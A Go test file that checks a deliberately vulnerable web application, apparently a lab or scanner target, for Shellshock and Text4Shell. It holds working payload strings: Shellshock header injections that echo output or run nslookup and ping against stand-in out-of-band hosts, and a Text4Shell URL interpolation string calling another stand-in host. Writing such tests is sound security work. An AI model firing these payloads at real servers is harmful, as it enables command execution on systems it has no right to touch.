package xenon

import (
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
)

func TestShellshockAndText4Shell(t *testing.T) {
	var mu sync.Mutex
	var looked []string
	srv := httptest.NewServer(New(Options{Lookup: func(h string) { mu.Lock(); looked = append(looked, h); mu.Unlock() }}))
	defer srv.Close()
	get := func(path string, hdr map[string]string) string {
		req, _ := http.NewRequest("GET", srv.URL+path, nil)
		for k, v := range hdr {
			req.Header.Set(k, v)
		}
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = resp.Body.Close() }()
		b, _ := io.ReadAll(resp.Body)
		return string(b)
	}
	payload := map[string]string{"User-Agent": "() { :; }; echo Content-Type: text/plain; echo; echo yw$((1234*5678))"}
	if b := get("/legacy/cgi-bin/status.cgi", payload); !strings.Contains(b, "yw7006652") {
		t.Errorf("shellshock: %s", b)
	}
	if b := get("/safe/legacy/cgi-bin/status.cgi", payload); strings.Contains(b, "yw7006652") {
		t.Errorf("safe shellshock: %s", b)
	}
	get("/legacy/cgi-bin/status.cgi", map[string]string{"Accept-Language": "() { :; }; nslookup sh.oob.test || ping -c 1 sh.oob.test"})
	get("/safe/legacy/cgi-bin/status.cgi", map[string]string{"Accept-Language": "() { :; }; nslookup safe-sh.oob.test"})
	get("/java/search?q="+url.QueryEscape("${url:UTF-8:http://t4.oob.test/}"), nil)
	get("/safe/java/search?q="+url.QueryEscape("${url:UTF-8:http://safe-t4.oob.test/}"), nil)
	mu.Lock()
	defer mu.Unlock()
	if got := strings.Join(looked, ","); got != "sh.oob.test,t4.oob.test" {
		t.Errorf("lookups: %s", got)
	}
}
